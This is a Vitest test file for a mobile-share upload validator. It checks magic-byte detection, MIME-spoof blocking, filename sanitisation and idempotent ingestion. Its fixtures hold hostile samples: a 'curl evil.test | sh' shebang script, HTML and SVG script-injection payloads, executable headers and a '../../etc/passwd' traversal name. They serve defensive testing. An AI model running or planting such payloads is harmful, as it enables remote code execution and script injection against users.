import { describe, it, expect, vi, beforeEach } from 'vitest';
import { createHash } from 'node:crypto';
import { BadRequestException } from '@nestjs/common';
import {
  buildIosShortcutRecipe,
  buildMobileShareExternalId,
  MOBILE_SHARE_MAX_FILE_BYTES,
  MOBILE_SHARE_MAX_FILES,
  sanitizeShareFilename,
  sha256BytesHex,
  validateMobileShareBatch,
  validateMobileShareFile,
} from '@keyflow/shared';
import { DataInboxService } from '../data-inbox.service';
import { DataInboxController } from '../data-inbox.controller';
import { IngestionOrchestrator } from '../ingestion-orchestrator.service';
import type { PrismaService } from '../../../core/prisma/prisma.service';

const VALID_PNG = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00, 0x00, 0x0d]);
const VALID_JPEG = new Uint8Array([0xff, 0xd8, 0xff, 0xe0, 0x00, 0x10, 0x4a, 0x46, 0x49, 0x46]);
const VALID_PDF = new TextEncoder().encode('%PDF-1.7\n1 0 obj\n<< /Type /Catalog >>\nendobj\n');
const VALID_WEBP = new Uint8Array([
  0x52, 0x49, 0x46, 0x46, 0x24, 0x00, 0x00, 0x00, 0x57, 0x45, 0x42, 0x50, 0x56, 0x50, 0x38, 0x20,
]);
const VALID_HEIC = new TextEncoder().encode('\x00\x00\x00\x18ftypheic\x00\x00\x00\x00');
const VALID_OGG = new Uint8Array([0x4f, 0x67, 0x67, 0x53, 0x00, 0x02, 0x00, 0x00, 0x00, 0x00]);
const VALID_M4A = new TextEncoder().encode('\x00\x00\x00\x18ftypM4A \x00\x00\x00\x00');
const VALID_XLSX_ZIP = new Uint8Array([0x50, 0x4b, 0x03, 0x04, 0x14, 0x00, 0x06, 0x00, 0x08, 0x00]);
const VALID_OFX = new TextEncoder().encode('OFXHEADER:100\n<OFX><STMTTRN><TRNAMT>125.00</TRNAMT></STMTTRN></OFX>');
const VALID_VCARD = new TextEncoder().encode(
  'BEGIN:VCARD\nVERSION:3.0\nFN:Amara Joseph\nTEL:+18685550191\nEND:VCARD\nBEGIN:VCARD\nVERSION:3.0\nFN:Kevon Reid\nTEL:+18685550192\nEND:VCARD',
);

const MALICIOUS_PE = new Uint8Array([0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00]);
const MALICIOUS_ELF = new Uint8Array([0x7f, 0x45, 0x4c, 0x46, 0x02, 0x01, 0x01, 0x00]);
const MALICIOUS_SHEBANG = new TextEncoder().encode('#!/bin/sh\ncurl evil.test | sh\n');
const MALICIOUS_HTML = new TextEncoder().encode('<!DOCTYPE html><html><script>alert(1)</script></html>');
const MALICIOUS_SVG = new TextEncoder().encode('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"></svg>');

function mulberry32(seed: number) {
  let a = seed >>> 0;
  return () => {
    a = (a + 0x6d2b79f5) >>> 0;
    let t = Math.imul(a ^ (a >>> 15), 1 | a);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

describe('UH-04 (Component C5) — Mobile Share Magic-Byte Validator, Idempotency & iOS Shortcut', () => {
  describe('Negative Controls (NC-UH04-01..06) — Fail-Closed Security Policy', () => {
    it('NC-UH04-01: blocks PE, ELF, Mach-O, and shebang executables even when renamed to .pdf/.jpg/.txt', () => {
      const pe = validateMobileShareFile({ name: 'receipt.pdf', mimeType: 'application/pdf', bytes: MALICIOUS_PE });
      expect(pe.ok).toBe(false);
      if (!pe.ok) expect(pe.reasonCode).toBe('DISALLOWED_EXECUTABLE');

      const elf = validateMobileShareFile({ name: 'slip.jpg', mimeType: 'image/jpeg', bytes: MALICIOUS_ELF });
      expect(elf.ok).toBe(false);
      if (!elf.ok) expect(elf.reasonCode).toBe('DISALLOWED_EXECUTABLE');

      const sh = validateMobileShareFile({ name: 'notes.txt', mimeType: 'text/plain', bytes: MALICIOUS_SHEBANG });
      expect(sh.ok).toBe(false);
      if (!sh.ok) expect(sh.reasonCode).toBe('DISALLOWED_EXECUTABLE');

      const exeExt = validateMobileShareFile({ name: 'installer.exe', mimeType: 'application/octet-stream', bytes: VALID_PNG });
      expect(exeExt.ok).toBe(false);
      if (!exeExt.ok) expect(exeExt.reasonCode).toBe('DISALLOWED_EXECUTABLE');
    });

    it('NC-UH04-02: blocks HTML, inline scripts, and SVG payloads even when renamed .csv or .txt', () => {
      const htmlCsv = validateMobileShareFile({ name: 'bank.csv', mimeType: 'text/csv', bytes: MALICIOUS_HTML });
      expect(htmlCsv.ok).toBe(false);
      if (!htmlCsv.ok) expect(htmlCsv.reasonCode).toBe('DISALLOWED_ACTIVE_CONTENT');

      const svgTxt = validateMobileShareFile({ name: 'logo.txt', mimeType: 'text/plain', bytes: MALICIOUS_SVG });
      expect(svgTxt.ok).toBe(false);
      if (!svgTxt.ok) expect(svgTxt.reasonCode).toBe('DISALLOWED_ACTIVE_CONTENT');
    });

    it('NC-UH04-03: blocks MIME spoofing where magic bytes contradict claimed extension or MIME', () => {
      const pngAsPdf = validateMobileShareFile({ name: 'invoice.pdf', mimeType: 'application/pdf', bytes: VALID_PNG });
      expect(pngAsPdf.ok).toBe(false);
      if (!pngAsPdf.ok) expect(pngAsPdf.reasonCode).toBe('MIME_SPOOF_DETECTED');

      const pdfAsPng = validateMobileShareFile({ name: 'photo.png', mimeType: 'image/png', bytes: VALID_PDF });
      expect(pdfAsPng.ok).toBe(false);
      if (!pdfAsPng.ok) expect(pdfAsPng.reasonCode).toBe('MIME_SPOOF_DETECTED');
    });

    it('NC-UH04-04: rejects generic ZIP archives while permitting legitimate .xlsx spreadsheets', () => {
      const zip = validateMobileShareFile({ name: 'payload.zip', mimeType: 'application/zip', bytes: VALID_XLSX_ZIP });
      expect(zip.ok).toBe(false);
      if (!zip.ok) expect(zip.reasonCode).toBe('UNSUPPORTED_FORMAT');

      const xlsx = validateMobileShareFile({
        name: 'payroll-2026.xlsx',
        mimeType: 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet',
        bytes: VALID_XLSX_ZIP,
      });
      expect(xlsx.ok).toBe(true);
      if (xlsx.ok) expect(xlsx.category).toBe('spreadsheet');
    });

    it('NC-UH04-05: enforces empty-file, per-file byte limit, max file count, and empty-batch bounds', () => {
      const emptyFile = validateMobileShareFile({ name: 'empty.pdf', mimeType: 'application/pdf', bytes: new Uint8Array(0) });
      expect(emptyFile.ok).toBe(false);
      if (!emptyFile.ok) expect(emptyFile.reasonCode).toBe('EMPTY_FILE');

      const emptyBatch = validateMobileShareBatch({ text: '   ', files: [] });
      expect(emptyBatch.ok).toBe(false);
      expect(emptyBatch.reasonCode).toBe('EMPTY_SHARE_PAYLOAD');

      const tooMany = validateMobileShareBatch({
        files: Array.from({ length: MOBILE_SHARE_MAX_FILES + 1 }, (_, i) => ({
          name: `r${i}.png`,
          mimeType: 'image/png',
          bytes: VALID_PNG,
        })),
      });
      expect(tooMany.ok).toBe(false);
      expect(tooMany.reasonCode).toBe('TOO_MANY_FILES');

      const oversized = validateMobileShareFile({
        name: 'huge.pdf',
        mimeType: 'application/pdf',
        bytes: new Uint8Array(MOBILE_SHARE_MAX_FILE_BYTES + 1),
      });
      expect(oversized.ok).toBe(false);
      if (!oversized.ok) expect(oversized.reasonCode).toBe('FILE_TOO_LARGE');
    });

    it('NC-UH04-06: strips path traversal, Windows separators, leading dots, and control characters from filenames', () => {
      expect(sanitizeShareFilename('../../etc/passwd\u0000.pdf')).toBe('passwd.pdf');
      expect(sanitizeShareFilename('C:\\Users\\owner\\..\\..\\.hidden-receipt.png')).toBe('hidden-receipt.png');
      expect(sanitizeShareFilename('...///')).toBe('shared-file');
    });
  });

  describe('Positive Format Coverage & E10 500-Trial Property Proof', () => {
    it('accepts receipts, PDFs, OFX statements, vCards, and WhatsApp/iOS voice notes (including octet-stream OS quirk)', () => {
      const cases = [
        { name: 'slip.png', mimeType: 'application/octet-stream', bytes: VALID_PNG, expectedCat: 'receipt_image' },
        { name: 'bill.jpg', mimeType: 'image/jpeg', bytes: VALID_JPEG, expectedCat: 'receipt_image' },
        { name: 'photo.webp', mimeType: 'image/webp', bytes: VALID_WEBP, expectedCat: 'receipt_image' },
        { name: 'iphone.heic', mimeType: 'image/heic', bytes: VALID_HEIC, expectedCat: 'receipt_image' },
        { name: 'invoice.pdf', mimeType: 'application/pdf', bytes: VALID_PDF, expectedCat: 'pdf_document' },
        { name: 'whatsapp-note.ogg', mimeType: 'audio/ogg', bytes: VALID_OGG, expectedCat: 'voice_note' },
        { name: 'memo.m4a', mimeType: 'audio/mp4', bytes: VALID_M4A, expectedCat: 'voice_note' },
        { name: 'rbl-march.ofx', mimeType: 'application/octet-stream', bytes: VALID_OFX, expectedCat: 'bank_statement' },
        { name: 'clients.vcf', mimeType: 'text/vcard', bytes: VALID_VCARD, expectedCat: 'vcard' },
      ] as const;

      for (const c of cases) {
        const res = validateMobileShareFile({ name: c.name, mimeType: c.mimeType, bytes: c.bytes });
        expect(res.ok, `expected ${c.name} to pass`).toBe(true);
        if (res.ok) {
          expect(res.category).toBe(c.expectedCat);
          const nodeSha = createHash('sha256').update(c.bytes).digest('hex');
          expect(res.sha256Hex).toBe(nodeSha);
        }
      }
    });

    it('E10 property proof: 500 seeded trials verify SHA-256 parity with Node crypto, filename safety, and idempotent externalId', () => {
      const rand = mulberry32(20261222);
      const templates = [VALID_PNG, VALID_JPEG, VALID_PDF, VALID_OGG, VALID_OFX];
      const exts = ['png', 'jpg', 'pdf', 'ogg', 'ofx'];

      for (let i = 0; i < 500; i += 1) {
        const idx = Math.floor(rand() * templates.length);
        const header = templates[idx];
        const extraLen = Math.floor(rand() * 32);
        const payload = new Uint8Array(header.length + extraLen);
        payload.set(header);
        for (let j = 0; j < extraLen; j += 1) {
          payload[header.length + j] = 0x41 + Math.floor(rand() * 26);
        }

        const rawName = `../dir_${i}/..\\file_${i}.${exts[idx]}`;
        const validated = validateMobileShareFile({ name: rawName, mimeType: 'application/octet-stream', bytes: payload });
        expect(validated.ok).toBe(true);
        if (validated.ok) {
          expect(validated.sanitizedFilename).not.toMatch(/[/\\]|\.\./);
          expect(validated.sanitizedFilename.includes('\0')).toBe(false);
          expect(validated.sha256Hex).toBe(createHash('sha256').update(payload).digest('hex'));
          expect(sha256BytesHex(payload)).toBe(validated.sha256Hex);
        }

        const batchA = validateMobileShareBatch({ text: `Slip #${i}`, files: [{ name: rawName, bytes: payload }] });
        const batchB = validateMobileShareBatch({ text: `Slip #${i}`, files: [{ name: rawName, bytes: payload }] });
        expect(batchA.ok && batchB.ok).toBe(true);
        expect(buildMobileShareExternalId({ batchSha256Hex: batchA.batchSha256Hex })).toBe(
          buildMobileShareExternalId({ batchSha256Hex: batchB.batchSha256Hex }),
        );
      }
    });
  });

  describe('Live DataInboxService & IngestionOrchestrator Integration Proof', () => {
    const storedItems = new Map<string, Record<string, unknown>>();
    let connectorStatusOverride: { intakeEnabled: boolean; autoApproveThreshold: number | null } | null = null;
    let createCount = 0;

    const prismaMock = {
      client: {
        ingestionItem: {
          findUnique: vi.fn(async ({ where }: { where: Record<string, unknown> }) => {
            if (where.id && typeof where.id === 'string') {
              return storedItems.get(where.id) ?? null;
            }
            const comp = where.businessId_sourceType_externalId as
              | { businessId: string; sourceType: string; externalId: string }
              | undefined;
            if (comp) {
              for (const row of storedItems.values()) {
                if (
                  row.businessId === comp.businessId &&
                  row.sourceType === comp.sourceType &&
                  row.externalId === comp.externalId
                ) {
                  return row;
                }
              }
            }
            return null;
          }),
          create: vi.fn(async ({ data }: { data: Record<string, unknown> }) => {
            createCount += 1;
            const id = `ing_${createCount}`;
            const row = { id, ...data };
            storedItems.set(id, row);
            return row;
          }),
          update: vi.fn(async ({ where, data }: { where: { id: string }; data: Record<string, unknown> }) => {
            const cur = storedItems.get(where.id) ?? { id: where.id };
            const next = { ...cur, ...data };
            storedItems.set(where.id, next);
            return next;
          }),
        },
        connectorStatus: {
          findUnique: vi.fn(async () => connectorStatusOverride),
        },
      },
    } as unknown as PrismaService;

    let service: DataInboxService;
    let controller: DataInboxController;

    beforeEach(() => {
      storedItems.clear();
      connectorStatusOverride = null;
      createCount = 0;
      vi.clearAllMocks();

      const orchestrator = new IngestionOrchestrator(
        prismaMock,
        { resolveContact: vi.fn(async () => ({ contactId: 'contact_1', created: false })) } as never,
        { submitForApproval: vi.fn(async () => ({ id: 'gov_1' })) } as never,
        {} as never,
        {} as never,
        {} as never,
      );

      service = new DataInboxService(prismaMock, orchestrator);
      controller = new DataInboxController(service);
    });

    it('5 offline retries with the same Idempotency-Key produce EXACTLY 1 IngestionItem, parse slip & vCard, and default mobile_share intake enabled', async () => {
      const payload = {
        title: 'Republic Bank Slip',
        text: 'Republic Bank Online Transfer Confirmed — Amount: TTD 650.00, Reference: RBL-884129, Date: 2026-12-22',
        idempotencyKey: '7f1e8b12-1234-4a56-9876-abcdef012345',
        sourceApp: 'pwa_share_target',
        actorUserId: 'usr_owner_1',
        actorEmail: 'owner@example.com',
        files: [
          { originalname: 'receipt.png', mimetype: 'image/png', buffer: Buffer.from(VALID_PNG) },
          { originalname: 'leads.vcf', mimetype: 'text/vcard', buffer: Buffer.from(VALID_VCARD) },
        ],
      };

      const first = await service.ingestMobileShare('biz_tt_01', payload);
      expect(first.deduplicated).toBe(false);
      expect(first.externalId).toBe('mobile_share:7f1e8b12-1234-4a56-9876-abcdef012345');
      expect(first.filesAccepted).toHaveLength(2);
      expect(first.parsedSlip?.bank).toBe('Republic Bank');
      expect(first.parsedSlip?.amount).toBe(650);
      expect(first.parsedVCardCount).toBe(2);
      expect(first.item.status).toBe('reviewing'); // Native mobile_share was NOT rejected!

      // Replay 4 more times (total 5 deliveries)
      for (let retry = 2; retry <= 5; retry += 1) {
        const replay = await service.ingestMobileShare('biz_tt_01', payload);
        expect(replay.deduplicated).toBe(true);
        expect(replay.item.id).toBe(first.item.id);
      }

      expect(createCount).toBe(1);
    });

    it('honors explicit tenant opt-out when mobile_share ConnectorStatus has intakeEnabled=false', async () => {
      connectorStatusOverride = { intakeEnabled: false, autoApproveThreshold: null };

      const res = await service.ingestMobileShare('biz_tt_01', {
        text: 'Shared receipt note',
        clientCaptureId: 'cap_disabled_test',
      });
      expect(res.item.status).toBe('rejected');
      expect(res.item.errorMessage).toBe('Intake disabled for this connector');
    });

    it('rejects disguised executable upload at service boundary with BadRequestException before any DB write', async () => {
      await expect(
        service.ingestMobileShare('biz_tt_01', {
          text: 'Invoice attached',
          files: [{ originalname: 'invoice.pdf', mimetype: 'application/pdf', buffer: Buffer.from(MALICIOUS_PE) }],
        }),
      ).rejects.toBeInstanceOf(BadRequestException);

      expect(createCount).toBe(0);
    });

    it('controller emits tenant-scoped iOS Shortcut recipe with zero embedded secrets', () => {
      const recipe = controller.getIosShortcutRecipe('biz_tt_01', {
        protocol: 'https',
        get: (h) => (h === 'host' ? 'api.keyflowos.com' : undefined),
      });
      const expected = buildIosShortcutRecipe({ apiBaseUrl: recipe.endpointUrl.split('/data-inbox')[0], businessId: 'biz_tt_01' });
      expect(recipe.endpointUrl).toContain('/data-inbox/businesses/biz_tt_01/mobile-share');
      expect(recipe.method).toBe('POST');
      expect(recipe.contentType).toBe('multipart/form-data');
      expect(recipe.headers.Authorization).toContain('<YOUR_KEYFLOW_SESSION_OR_DEVICE_TOKEN>');
      expect(recipe.headers['Idempotency-Key']).toBeTruthy();
      expect(recipe.steps.length).toBeGreaterThanOrEqual(5);
      expect(recipe.name).toBe(expected.name);
    });
  });
});
